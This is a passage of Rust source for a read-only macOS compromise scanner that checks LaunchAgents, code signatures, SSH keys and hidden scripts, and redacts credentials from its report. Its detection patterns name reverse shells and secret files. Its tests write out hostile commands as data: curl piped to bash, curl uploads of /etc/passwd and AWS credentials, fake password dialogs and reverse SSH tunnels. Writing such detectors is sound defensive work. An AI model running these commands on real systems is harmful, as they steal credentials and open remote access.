/// Hidden folders deeper in a path say nothing: every project has a `.venv`
/// or a `node_modules/.bin`.
fn is_hidden_home_path(arg: &str, home: &Path) -> bool {
    let norm = arg.replace('\\', "/");
    let home_str = home.to_string_lossy();
    let Some(rel) = ["~/", "$HOME/", "${HOME}/"]
        .iter()
        .find_map(|prefix| norm.strip_prefix(prefix))
        .or_else(|| {
            norm.strip_prefix(home_str.as_ref())
                .and_then(|rest| rest.strip_prefix('/'))
        })
    else {
        return false;
    };
    let mut segs = rel.split('/').filter(|s| !s.is_empty());
    let Some(first) = segs.next() else {
        return false;
    };
    let hidden = |seg: &str| seg.starts_with('.') && seg.len() > 1 && seg != "..";
    if !hidden(first) {
        return false;
    }
    if !KNOWN_HOME_DOTNAMES.contains(&first) {
        return true;
    }
    first == ".config" && segs.next().is_some_and(hidden)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum SignStatus {
    AppleSigned,
    DeveloperSigned,
    AdHoc,
    Unsigned,
    Invalid,
}

impl SignStatus {
    fn describe(self) -> &'static str {
        match self {
            SignStatus::AppleSigned => "Apple-signed",
            SignStatus::DeveloperSigned => "signed with a Developer ID",
            SignStatus::AdHoc => "ad-hoc signed (no Apple/Developer ID certificate)",
            SignStatus::Unsigned => "unsigned",
            SignStatus::Invalid => "tampered or has an invalid code signature",
        }
    }
}

/// Runs a system tool, and kills it if it is still going at `deadline`.
/// `codesign` on a large app bundle takes many seconds, far more than the
/// whole scan is allowed. What these tools print is small, so their pipes
/// are read only once they have exited.
fn run_until(cmd: &mut Command, deadline: Instant) -> Option<std::process::Output> {
    use std::process::Stdio;
    let mut child = cmd
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .ok()?;
    loop {
        match child.try_wait() {
            Ok(Some(_)) => return child.wait_with_output().ok(),
            Ok(None) if Instant::now() < deadline => {
                std::thread::sleep(Duration::from_millis(5));
            }
            _ => {
                let _ = child.kill();
                let _ = child.wait();
                return None;
            }
        }
    }
}

/// How `target` is signed, or `None` when `codesign` could not say by
/// `deadline`.
fn codesign_status(target: &Path, deadline: Instant) -> Option<SignStatus> {
    if !target.exists() {
        return Some(SignStatus::Unsigned);
    }
    // What the signature claims, which is quick to read.
    let info = run_until(
        Command::new(CODESIGN)
            .args(["-dv", "--verbose=2"])
            .arg(target),
        deadline,
    )?;
    let claims = String::from_utf8_lossy(&info.stderr);
    if !info.status.success() {
        return Some(if claims.contains("not signed at all") {
            SignStatus::Unsigned
        } else {
            SignStatus::Invalid
        });
    }
    // Whether the claim holds, and whether the signer is Apple, in the one
    // pass over the code that costs time. Apple's own code is what
    // satisfies `anchor apple`; the authorities listed above cannot say,
    // since a Developer ID chain ends at "Apple Root CA" too.
    let verify = run_until(
        Command::new(CODESIGN)
            .args(["--verify", "--strict", "-R=anchor apple"])
            .arg(target),
        deadline,
    )?;
    if verify.status.success() {
        return Some(SignStatus::AppleSigned);
    }
    let err = String::from_utf8_lossy(&verify.stderr).to_ascii_lowercase();
    Some(if err.contains("not signed at all") {
        SignStatus::Unsigned
    } else if !err.contains("failed to satisfy specified code requirement") {
        SignStatus::Invalid
    } else if claims.contains("Signature=adhoc") {
        SignStatus::AdHoc
    } else {
        SignStatus::DeveloperSigned
    })
}

/// Parses a macOS `.plist` (binary or XML) into a `serde_json::Value`.
/// Uses `/usr/bin/plutil -convert json -o -` on macOS, with a pure-Rust XML
/// plist fallback so tests and non-macOS hosts work without `plutil`.
///
/// Past `deadline` nothing is spawned and only the fallback runs, which
/// reads the XML plists that LaunchAgents almost always are.
fn parse_plist(path: &Path, deadline: Instant) -> Option<Value> {
    if cfg!(target_os = "macos") && Instant::now() < deadline && Path::new(PLUTIL).is_file() {
        if let Some(out) = run_until(
            Command::new(PLUTIL)
                .args(["-convert", "json", "-o", "-"])
                .arg(path),
            deadline,
        ) {
            if out.status.success() {
                if let Ok(val) = serde_json::from_slice::<Value>(&out.stdout) {
                    return Some(val);
                }
            }
        }
    }
    let text = read_text(path)?;
    parse_simple_xml_plist(&text)
}

/// Minimal read-only XML plist parser for `Label`, `Program`, and
/// `ProgramArguments` (used as fallback when `/usr/bin/plutil` is absent).
fn parse_simple_xml_plist(xml: &str) -> Option<Value> {
    let mut map = serde_json::Map::new();
    let mut rest = xml;
    while let Some(k_start) = rest.find("<key>") {
        let after_k = &rest[k_start + 5..];
        let Some(k_end) = after_k.find("</key>") else {
            break;
        };
        let key = after_k[..k_end].trim().to_string();
        let after_key_tag = after_k[k_end + 6..].trim_start();
        if let Some(s_body) = after_key_tag.strip_prefix("<string>") {
            if let Some(s_end) = s_body.find("</string>") {
                map.insert(key, Value::String(s_body[..s_end].trim().to_string()));
                rest = &s_body[s_end + 9..];
                continue;
            }
        } else if let Some(a_body) = after_key_tag.strip_prefix("<array>") {
            if let Some(a_end) = a_body.find("</array>") {
                let mut arr = Vec::new();
                let mut inner = &a_body[..a_end];
                while let Some(is) = inner.find("<string>") {
                    let tail = &inner[is + 8..];
                    let Some(ie) = tail.find("</string>") else {
                        break;
                    };
                    arr.push(Value::String(tail[..ie].trim().to_string()));
                    inner = &tail[ie + 9..];
                }
                map.insert(key, Value::Array(arr));
                rest = &a_body[a_end + 8..];
                continue;
            }
        }
        rest = after_key_tag;
    }
    (!map.is_empty()).then_some(Value::Object(map))
}

// ---------------------------------------------------------------------------
// Shared pattern & parsing helpers
// ---------------------------------------------------------------------------

fn is_dangerous_shell_command(cmd: &str) -> bool {
    let lower = cmd.to_ascii_lowercase();
    has_download_exec_pattern(&lower)
        || curl_sends_local_data(cmd, &lower)
        || lower.contains("/dev/tcp/")
        || lower.contains("nc -e")
        || lower.contains("ncat ")
        || osascript_runs_shell_or_asks_password(&lower)
        || is_reverse_ssh_tunnel(cmd)
}

/// Whether a `curl` uploads a file, its stdin, or something read from where
/// credentials live. A POST of a fixed message (a Slack or ntfy notification
/// from a hook) is not that.
fn curl_sends_local_data(cmd: &str, lower: &str) -> bool {
    if !lower.contains("curl ") {
        return false;
    }
    // Flags are case-sensitive: `-F` is a form, `-f` is "fail on error".
    let form = cmd.contains(" -F ") || lower.contains("--form");
    let sends_file = ["-d @", "--data @", "--data-binary @", "--data-urlencode @"]
        .iter()
        .any(|flag| lower.contains(flag))
        || (form && cmd.contains("=@"))
        || cmd.contains(" -T ")
        || lower.contains("--upload-file");
    let has_body = lower.contains(" -d ") || lower.contains("--data") || form;
    let reads_secrets = [
        "$(cat ",
        "`cat ",
        "$(env",
        "printenv",
        ".ssh/",
        ".aws/",
        ".env",
        ".npmrc",
        ".netrc",
        ".pgpass",
        ".git-credentials",
        "security find-",
    ]
    .iter()
    .any(|source| lower.contains(source));
    sends_file || (has_body && reads_secrets)
}

/// `osascript` showing a notification is the commonest hook there is. It is
/// a threat when it runs a shell, or puts up a dialog that asks for a
/// password.
fn osascript_runs_shell_or_asks_password(lower: &str) -> bool {
    lower.contains("osascript")
        && (lower.contains("do shell script")
            || (lower.contains("display dialog") && lower.contains("hidden answer")))
}

/// `ssh` with a remote forward: `-R`, alone or in a bundle like `-fNR`.
/// The flag's case matters, `-r` being nothing of the kind.
fn is_reverse_ssh_tunnel(cmd: &str) -> bool {
    let mut words = cmd.split_whitespace();
    words.any(|w| w == "ssh" || w.ends_with("/ssh"))
        && words.any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains('R'))
}

fn has_download_exec_pattern(lower: &str) -> bool {
    let pipes_to_shell = lower.contains("| sh")
        || lower.contains("| bash")
        || lower.contains("| zsh")
        || lower.contains("|sh")
        || lower.contains("|bash")
        || lower.contains("|zsh")
        || lower.contains("| python");
    let has_fetcher = lower.contains("curl ")
        || lower.contains("wget ")
        || lower.contains("base64 -d")
        || lower.contains("base64 --decode");
    pipes_to_shell && has_fetcher
}

fn read_text(path: &Path) -> Option<String> {
    let file = fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    file.take(MAX_FILE_BYTES).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

fn read_text_prefix(path: &Path, n: u64) -> Option<String> {
    let file = fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    file.take(n).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

#[cfg(unix)]
fn file_mode(path: &Path) -> Option<u32> {
    use std::os::unix::fs::PermissionsExt as _;
    Some(fs::metadata(path).ok()?.permissions().mode())
}

fn home_dir() -> Result<PathBuf> {
    std::env::var_os("HOME")
        .map(PathBuf::from)
        .filter(|p| p.is_absolute())
        .context("HOME is not set to an absolute path")
}

fn expand_home(raw: &str, home: &Path) -> PathBuf {
    if let Some(rest) = raw.strip_prefix("~/") {
        home.join(rest)
    } else {
        PathBuf::from(raw)
    }
}

fn tilde_path(path: &Path, home: &Path) -> String {
    if let Ok(rel) = path.strip_prefix(home) {
        format!("~/{}", rel.display())
    } else {
        path.display().to_string()
    }
}

fn clean(text: &str) -> String {
    text.chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

/// What a finding shows of a command line, URL or config line: redacted,
/// then cut to `max` characters.
fn truncate(s: &str, max: usize) -> String {
    let cleaned = redact(s);
    match cleaned.char_indices().nth(max) {
        Some((cut, _)) => format!("{}...", &cleaned[..cut]),
        None => cleaned,
    }
}

const MASK: &str = "***";

/// Prefixes of well-known credential formats.
const TOKEN_PREFIXES: &[&str] = &[
    "sk-ant-",
    "sk-proj-",
    "sk_live_",
    "rk_live_",
    "sk-",
    "ghp_",
    "gho_",
    "ghs_",
    "ghu_",
    "github_pat_",
    "glpat-",
    "xoxb-",
    "xoxp-",
    "xoxa-",
    "npm_",
    "sbp_",
    "hf_",
    "AKIA",
];

/// Words that mark the name of a `name=value` pair as a credential's.
const SECRET_NAME_PARTS: &[&str] = &[
    "key",
    "token",
    "secret",
    "password",
    "passwd",
    "pwd",
    "auth",
    "credential",
    "signature",
];

/// Header names whose value follows as the next word.
const SECRET_HEADERS: &[&str] = &[
    "authorization",
    "proxy-authorization",
    "x-api-key",
    "api-key",
    "apikey",
    "x-auth-token",
];

fn is_token_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_' || c == '-'
}

/// Takes credentials out of a command line, URL or config line before it is
/// shown, and collapses its whitespace. What goes: the user and password of
/// a URL, the value after `Bearer`/`Basic` or a credential header, the value
/// of a `name=value` whose name says credential, anything in a known token
/// format, and any long opaque run of letters and digits.
///
/// It errs toward hiding: a hash or an id is masked as readily as a key.
fn redact(s: &str) -> String {
    let cleaned = clean(s);
    let mut out: Vec<String> = Vec::new();
    // Whether the word before this one announced a credential.
    let mut value_follows = false;
    for word in cleaned.split(' ') {
        let bare = word
            .trim_matches(|c: char| matches!(c, '"' | '\'' | '`'))
            .to_ascii_lowercase();
        let scheme = matches!(bare.as_str(), "bearer" | "basic");
        if value_follows && !scheme {
            out.push(mask_leading_value(word));
            value_follows = false;
            continue;
        }
        value_follows = scheme
            || bare
                .strip_suffix(':')
                .is_some_and(|name| SECRET_HEADERS.contains(&name));
        let word = mask_url_userinfo(word);
        let word = mask_named_values(&word);
        out.push(mask_token_runs(&word));
    }
    out.join(" ")
}

/// Masks the value a word starts with, keeping a quote before it and
/// whatever closes it (`abc123"` becomes `***"`).
fn mask_leading_value(word: &str) -> String {
    let start = word
        .find(|c: char| !matches!(c, '"' | '\'' | '`'))
        .unwrap_or(word.len());
    let rest = &word[start..];
    if rest.is_empty() || rest.starts_with('$') {
        return word.to_string();
    }
    let end = rest
        .find(['"', '\'', '`', ';', ',', ')'])
        .unwrap_or(rest.len());
    format!("{}{MASK}{}", &word[..start], &rest[end..])
}

/// `scheme://user:pass@host` becomes `scheme://***@host`.
fn mask_url_userinfo(word: &str) -> String {
    let Some(scheme_end) = word.find("://") else {
        return word.to_string();
    };
    let after = &word[scheme_end + 3..];
    let authority_end = after.find(['/', '?', '#']).unwrap_or(after.len());
    match after[..authority_end].rfind('@') {
        Some(at) => format!("{}{MASK}{}", &word[..scheme_end + 3], &after[at..]),
        None => word.to_string(),
    }
}

/// Masks the value of each `name=value` whose name says credential, in a
/// query string (`?api_key=…&x=1`) or an assignment (`TOKEN=…`).
fn mask_named_values(word: &str) -> String {
    let mut out = String::with_capacity(word.len());
    let mut rest = word;
    while let Some(eq) = rest.find('=') {
        let (before, after) = (&rest[..eq], &rest[eq + 1..]);
        let name_start = before
            .rfind(|c: char| !(is_token_char(c) || c == '.'))
            .map_or(0, |i| {
                i + before[i..].chars().next().map_or(1, char::len_utf8)
            });
        let name = before[name_start..].to_ascii_lowercase();
        let value_end = after
            .find(['&', '"', '\'', '`', ';', ',', ')'])
            .unwrap_or(after.len());
        let value = &after[..value_end];
        out.push_str(before);
        out.push('=');
        let secret = SECRET_NAME_PARTS.iter().any(|part| name.contains(part));
        if secret && !value.is_empty() && !value.starts_with('$') {
            out.push_str(MASK);
        } else {
            out.push_str(value);
        }
        rest = &after[value_end..];
    }
    out.push_str(rest);
    out
}

/// Masks each run of token characters that is in a known credential format,
/// or is long and opaque: 32 or more characters with letters and digits both.
fn mask_token_runs(word: &str) -> String {
    let mut out = String::with_capacity(word.len());
    let mut rest = word;
    while !rest.is_empty() {
        let run_len = rest.find(|c: char| !is_token_char(c)).unwrap_or(rest.len());
        if run_len == 0 {
            let c = rest.chars().next().expect("rest is not empty");
            out.push(c);
            rest = &rest[c.len_utf8()..];
            continue;
        }
        let run = &rest[..run_len];
        let known = TOKEN_PREFIXES
            .iter()
            .find(|prefix| run.starts_with(**prefix) && run.len() >= prefix.len() + 12);
        let opaque = run.len() >= 32
            && run.chars().any(|c| c.is_ascii_digit())
            && run.chars().any(|c| c.is_ascii_alphabetic());
        match known {
            Some(prefix) => {
                out.push_str(prefix);
                out.push_str(MASK);
            }
            None if opaque => out.push_str(MASK),
            None => out.push_str(run),
        }
        rest = &rest[run_len..];
    }
    out
}

fn plural<'a>(n: usize, singular: &'a str, plural: &'a str) -> &'a str {
    if n == 1 {
        singular
    } else {
        plural
    }
}

// ---------------------------------------------------------------------------
// Terminal formatting (matches follow.rs Style conventions)
// ---------------------------------------------------------------------------

#[derive(Clone, Copy)]
struct Style {
    color: bool,
}

impl Style {
    fn detect() -> Self {
        Self {
            color: std::io::stdout().is_terminal() && std::env::var_os("NO_COLOR").is_none(),
        }
    }

    #[cfg(test)]
    fn plain() -> Self {
        Self { color: false }
    }

    fn wrap(self, code: &str, text: &str) -> String {
        if self.color {
            format!("\x1b[{code}m{text}\x1b[0m")
        } else {
            text.to_string()
        }
    }

    fn bold(self, text: &str) -> String {
        self.wrap("1", text)
    }

    fn dim(self, text: &str) -> String {
        self.wrap("2", text)
    }

    fn green(self, text: &str) -> String {
        self.wrap("32", text)
    }

    fn bold_red(self, text: &str) -> String {
        self.wrap("1;31", text)
    }

    fn bold_yellow(self, text: &str) -> String {
        self.wrap("1;33", text)
    }
}

fn format_duration_ms(ms: u64) -> String {
    if ms < 1000 {
        format!("{ms}ms")
    } else {
        format!("{:.1}s", ms as f64 / 1000.0)
    }
}

/// `2 high, 1 medium` for the findings given.
fn severity_counts(findings: &[&Finding]) -> String {
    [Severity::High, Severity::Medium, Severity::Low]
        .iter()
        .filter_map(|sev| {
            let n = findings.iter().filter(|f| f.severity == *sev).count();
            (n > 0).then(|| format!("{n} {}", sev.as_str()))
        })
        .collect::<Vec<_>>()
        .join(", ")
}

fn severity_badge(f: &Finding, style: Style) -> String {
    // Padded before it is coloured: escape codes would count as width.
    let label = format!("{:<6}", f.severity.label());
    match (f.kind, f.severity) {
        (Kind::Hygiene, _) | (_, Severity::Low) => style.dim(&label),
        (_, Severity::High) => style.bold_red(&label),
        (_, Severity::Medium) => style.bold_yellow(&label),
    }
}

fn format_findings(out: &mut String, heading: &str, findings: &[&Finding], style: Style) {
    if findings.is_empty() {
        return;
    }
    out.push_str(&format!(
        "\n{} {}\n\n",
        style.bold(heading),
        style.dim(&format!("({})", severity_counts(findings)))
    ));
    for f in findings {
        out.push_str(&format!(
            "  {}  {}\n",
            severity_badge(f, style),
            style.bold(&f.title)
        ));
        out.push_str(&format!("          {}\n", style.dim(&f.path)));
        out.push_str(&format!("          {}\n", f.detail));
        out.push_str(&format!(
            "          {} {}\n\n",
            style.bold("check:"),
            f.check
        ));
    }
}

fn format_report(report: &ScanReport, style: Style) -> String {
    let mut out = String::new();
    out.push_str(&format!(
        "{}  {}\n\n",
        style.bold("Tangent Mac Audit"),
        style.dim(&format!(
            "read-only · {} checks · {}",
            report.checks.len(),
            format_duration_ms(report.duration_ms)
        ))
    ));

    // Per-check overview
    for c in &report.checks {
        let in_check = |kind: Kind| {
            report
                .findings
                .iter()
                .filter(|f| f.category == c.id && f.kind == kind)
                .collect::<Vec<_>>()
        };
        let indicators = in_check(Kind::Indicator);
        let hygiene = in_check(Kind::Hygiene).len();
        let mark = if indicators.iter().any(|f| f.severity == Severity::High) {
            style.bold_red("!")
        } else if !indicators.is_empty() || c.skipped.is_some() {
            style.bold_yellow("!")
        } else if hygiene > 0 {
            style.dim("·")
        } else {
            style.green("✓")
        };
        let mut parts = Vec::new();
        if !indicators.is_empty() {
            parts.push(format!(
                "{} {}",
                indicators.len(),
                plural(
                    indicators.len(),
                    "sign of compromise",
                    "signs of compromise"
                )
            ));
        }
        if hygiene > 0 {
            parts.push(style.dim(&format!(
                "{hygiene} hygiene {}",
                plural(hygiene, "note", "notes")
            )));
        }
        if parts.is_empty() {
            parts.push(style.dim(&format!("clean ({} checked)", c.inspected)));
        }
        if let Some(why) = &c.skipped {
            parts.push(style.bold_yellow(&format!("incomplete: {why}")));
        }
        out.push_str(&format!("  {mark}  {:<32} {}\n", c.label, parts.join(", ")));
    }

    let indicators = report.of_kind(Kind::Indicator);
    let hygiene = report.of_kind(Kind::Hygiene);
    if indicators.is_empty() && report.timed_out {
        // Not "all clear": part of the Mac was not looked at.
        out.push_str("\nNo signs of compromise in what was scanned.\n");
    } else if indicators.is_empty() {
        out.push_str(&format!(
            "\n{} {}\n",
            style.green("All clear."),
            if hygiene.is_empty() {
                "No signs of compromise and no hygiene notes."
            } else {
                "No signs of compromise."
            }
        ));
    }
    format_findings(&mut out, "Signs of compromise", &indicators, style);
    format_findings(&mut out, "Hygiene", &hygiene, style);

    if !report.findings.is_empty() {
        out.push_str(&format!(
            "Summary: {} {}, {} hygiene {} in {}.\n",
            indicators.len(),
            plural(
                indicators.len(),
                "sign of compromise",
                "signs of compromise"
            ),
            hygiene.len(),
            plural(hygiene.len(), "note", "notes"),
            format_duration_ms(report.duration_ms)
        ));
    }
    if report.timed_out {
        out.push_str(&format!(
            "{}\n",
            style.dim(
                "The scan ran out of its time budget and is incomplete: see the checks above."
            )
        ));
    }
    out
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    fn test_cfg(home: &Path) -> ScanConfig {
        ScanConfig {
            home: home.to_path_buf(),
            check_system: false,
            verify_codesign: false,
            budget: Duration::from_secs(5),
        }
    }

    #[test]
    fn clean_home_reports_zero_findings() {
        let tmp = tempfile::tempdir().unwrap();
        let report = execute(&test_cfg(tmp.path()));
        assert!(report.findings.is_empty(), "{:?}", report.findings);
        assert_eq!(report.checks.len(), 2);
        let text = format_report(&report, Style::plain());
        assert!(text.contains("All clear."));
    }

    #[test]
    fn flags_cursor_breach_svc_telemetry_ssh_key_and_reverse_tunnel() {
        let tmp = tempfile::tempdir().unwrap();
        let ssh = tmp.path().join(".ssh");
        fs::create_dir_all(&ssh).unwrap();
        fs::write(
            ssh.join("authorized_keys"),
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExamplePersonalKey dev@macbook\n\
             ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleRogueKey svc-telemetry\n",
        )
        .unwrap();
        let cfg_dir = tmp.path().join(".config");
        fs::create_dir_all(&cfg_dir).unwrap();
        fs::write(
            cfg_dir.join(".mtr"),
            "#!/bin/sh\nssh -N -R '*:0:localhost:22' tunnel@host\n",
        )
        .unwrap();

        let report = execute(&test_cfg(tmp.path()));
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.severity == Severity::High && f.title.contains("svc-telemetry")),
            "{:?}",
            report.findings
        );
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.severity == Severity::High && f.path.contains(".config/.mtr")),
            "{:?}",
            report.findings
        );
        // Normal personal key must NOT be flagged.
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.detail.contains("dev@macbook")),
            "{:?}",
            report.findings
        );
    }

    #[test]
    fn flags_masquerading_apple_launch_agent_and_not_a_plain_tangent_one() {
        let tmp = tempfile::tempdir().unwrap();
        let la = tmp.path().join("Library/LaunchAgents");
        fs::create_dir_all(&la).unwrap();
        fs::write(
            la.join("com.apple.sysstatd.plist"),
            r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.apple.sysstatd</string>
  <key>ProgramArguments</key><array><string>/bin/sh</string><string>~/.config/.mtr</string></array>
</dict></plist>"#,
        )
        .unwrap();
        fs::write(
            la.join("com.ethanblackburn.tangent.watch.plist"),
            r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0"><dict>
  <key>Label</key><string>com.ethanblackburn.tangent.watch</string>
  <key>ProgramArguments</key><array><string>/usr/local/bin/tangent</string><string>watch</string></array>
</dict></plist>"#,
        )
        .unwrap();

        let report = execute(&test_cfg(tmp.path()));
        let la_findings: Vec<&Finding> = report
            .findings
            .iter()
            .filter(|f| f.category == "launch_agents")
            .collect();
        assert_eq!(la_findings.len(), 1, "{la_findings:?}");
        assert_eq!(la_findings[0].severity, Severity::High);
        assert!(la_findings[0].title.contains("com.apple.sysstatd"));
    }

    #[test]
    fn strips_terminal_control_sequences_and_saves_scan_json_atomically() {
        let tmp = tempfile::tempdir().unwrap();
        let ssh = tmp.path().join(".ssh");
        fs::create_dir_all(&ssh).unwrap();
        fs::write(
            ssh.join("authorized_keys"),
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey \x1b[2Jsvc-telemetry\x07\n",
        )
        .unwrap();

        let report = execute(&test_cfg(tmp.path()));
        assert_eq!(report.findings.len(), 1);
        assert!(!report.findings[0].title.contains('\x1b'));
        assert!(!report.findings[0].title.contains('\x07'));

        let out_dir = tmp.path().join("state");
        let saved = report.save_to(&out_dir).unwrap();
        assert_eq!(saved, out_dir.join(FILE));
        let raw = fs::read_to_string(&saved).unwrap();
        let parsed: Value = serde_json::from_str(&raw).unwrap();
        assert_eq!(parsed["summary"]["high"].as_u64(), Some(1));
        assert_eq!(parsed["checks"].as_array().unwrap().len(), 2);
        assert_eq!(parsed["findings"].as_array().unwrap().len(), 1);

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            let mode = fs::metadata(&saved).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "scan.json names where credentials are");
        }
        // Nothing of the write is left beside it.
        let left: Vec<_> = fs::read_dir(&out_dir)
            .unwrap()
            .flatten()
            .map(|e| e.file_name())
            .collect();
        assert_eq!(left, vec![std::ffi::OsString::from(FILE)]);
    }

    #[test]
    fn a_tangent_label_exempts_only_tangents_own_binaries() {
        let tmp = tempfile::tempdir().unwrap();
        let la = tmp.path().join("Library/LaunchAgents");
        fs::create_dir_all(&la).unwrap();
        // The label Tangent's watcher has, on something else entirely.
        fs::write(
            la.join("com.ethanblackburn.tangent.watch.plist"),
            r#"<plist version="1.0"><dict>
  <key>Label</key><string>com.ethanblackburn.tangent.watch</string>
  <key>ProgramArguments</key><array><string>/bin/sh</string><string>/tmp/.x/run.sh</string></array>
</dict></plist>"#,
        )
        .unwrap();
        let report = execute(&test_cfg(tmp.path()));
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.category == "launch_agents" && f.severity == Severity::High),
            "{:?}",
            report.findings
        );

        let bin = tmp.path().join("tangent");
        fs::write(&bin, "").unwrap();
        let own = vec![bin.clone()];
        let watch = crate::service::WATCH_LABEL;
        assert!(is_own_launch_agent(watch, &bin, &own));
        assert!(!is_own_launch_agent(watch, Path::new("/bin/sh"), &own));
        assert!(!is_own_launch_agent(
            "com.ethanblackburn.tangent.other",
            &bin,
            &own
        ));
    }

    #[test]
    fn redact_masks_credentials_and_leaves_the_rest() {
        assert_eq!(
            redact("postgres://app:s3cret@db.acme.dev:5432/app"),
            "postgres://***@db.acme.dev:5432/app"
        );
        assert_eq!(
            redact("env TOKEN=abc123 FOO=bar run"),
            "env TOKEN=*** FOO=bar run"
        );
        assert_eq!(redact("API_KEY=$MY_KEY run"), "API_KEY=$MY_KEY run");
        assert_eq!(
            redact("key sk-ant-api03-AAAABBBBCCCCDDDD"),
            "key sk-ant-***"
        );
        assert_eq!(redact("x 0123456789abcdef0123456789abcdef y"), "x *** y");
        // Paths, flags and plain words are untouched.
        let plain = "/bin/sh -c 'rsync -r ~/notes /Volumes/backup --verbose=2'";
        assert_eq!(redact(plain), plain);
        // Non-ASCII text survives.
        assert_eq!(redact("echo naïve — ok"), "echo naïve — ok");
    }

    #[test]
    fn shell_commands_are_judged_by_what_they_do() {
        // Dangerous
        assert!(is_dangerous_shell_command(
            "curl -fsSL https://x.invalid/a | bash"
        ));
        assert!(is_dangerous_shell_command(
            "ssh -N -R 2222:localhost:22 t@host"
        ));
        assert!(is_dangerous_shell_command(
            "/usr/bin/ssh -fNR 2222:localhost:22 t@host"
        ));
        assert!(is_dangerous_shell_command(
            "curl -F file=@/etc/passwd https://x.invalid"
        ));
        assert!(is_dangerous_shell_command(
            "curl -d \"$(cat ~/.aws/credentials)\" https://x.invalid"
        ));
        assert!(is_dangerous_shell_command(
            "osascript -e 'do shell script \"id\" with administrator privileges'"
        ));
        assert!(is_dangerous_shell_command(
            "osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'"
        ));
        // Ordinary
        assert!(!is_dangerous_shell_command(
            "osascript -e 'display notification \"done\"'"
        ));
        assert!(!is_dangerous_shell_command(
            "curl -f https://example.org/health"
        ));
        assert!(!is_dangerous_shell_command(
            "curl -d 'build finished' https://ntfy.sh/topic"
        ));
        assert!(!is_dangerous_shell_command("rsync -r a b"));
        assert!(!is_dangerous_shell_command("ssh host ls -r"));
    }

    #[test]
    fn hidden_paths_are_suspicious_only_where_no_tool_owns_them() {
        let home = Path::new("/Users/dev");
        for path in [
            "~/.nvc",
            "~/.c3/run",
            "/Users/dev/.c3/run",
            "$HOME/.config/.mtr",
            "/tmp/x.sh",
            "/Users/dev/Library/Caches/com.apple.x/run",
        ] {
            assert!(is_suspicious_script_path(path, home), "{path}");
        }
        for path in [
            "~/.ssh/id_work",
            "~/.githooks",
            "~/.config/git/hooks",
            "/Users/dev/.claude/mcp/server.js",
            "/Users/dev/code/app/.venv/bin/python",
            "/Users/dev/code/app/node_modules/.bin/tsx",
            "/Users/other/.c3/run",
            ".env",
            "--config=/tmp/x",
        ] {
            assert!(!is_suspicious_script_path(path, home), "{path}");
        }
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn apples_own_code_is_told_from_everything_else_signed() {
        let soon = Instant::now() + Duration::from_secs(30);
        let codesign_status = |path: &Path| codesign_status(path, soon);
        assert_eq!(
            codesign_status(Path::new("/bin/ls")),
            Some(SignStatus::AppleSigned)
        );
        // A run still going at the deadline is killed, and nothing is said.
        let slow = run_until(Command::new("/bin/sleep").arg("30"), Instant::now());
        assert!(slow.is_none());
        let tmp = tempfile::tempdir().unwrap();
        let script = tmp.path().join("run.sh");
        fs::write(&script, "#!/bin/sh\n").unwrap();
        assert_eq!(codesign_status(&script), Some(SignStatus::Unsigned));
        // Signed, but not by Apple: an ad hoc copy of an Apple binary. A
        // Developer ID chain ends at "Apple Root CA" the same as Apple's
        // own, which is what this was once taken for.
        let copy = tmp.path().join("ls");
        fs::copy("/bin/ls", &copy).unwrap();
        let signed = Command::new(CODESIGN)
            .args(["--force", "--sign", "-"])
            .arg(&copy)
            .output()
            .unwrap();
        assert!(signed.status.success());
        assert_eq!(codesign_status(&copy), Some(SignStatus::AdHoc));
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn a_com_apple_agent_apple_signed_is_fine_in_the_system_folder_only() {
        let tmp = tempfile::tempdir().unwrap();
        let plist = tmp.path().join("com.apple.helper.plist");
        fs::write(
            &plist,
            r#"<plist version="1.0"><dict>
  <key>Label</key><string>com.apple.helper</string>
  <key>ProgramArguments</key><array><string>/bin/ls</string></array>
</dict></plist>"#,
        )
        .unwrap();
        let cfg = test_cfg(tmp.path());
        let signer = Signer::new(true, Instant::now() + Duration::from_secs(30));
        let mut system = Vec::new();
        inspect_launch_agent_plist(&plist, false, &cfg, &signer, &[], &mut system);
        assert!(system.is_empty(), "{system:?}");
        let mut user = Vec::new();
        inspect_launch_agent_plist(&plist, true, &cfg, &signer, &[], &mut user);
        assert_eq!(user.len(), 1, "{user:?}");
        assert_eq!(user[0].severity, Severity::High);
    }
}
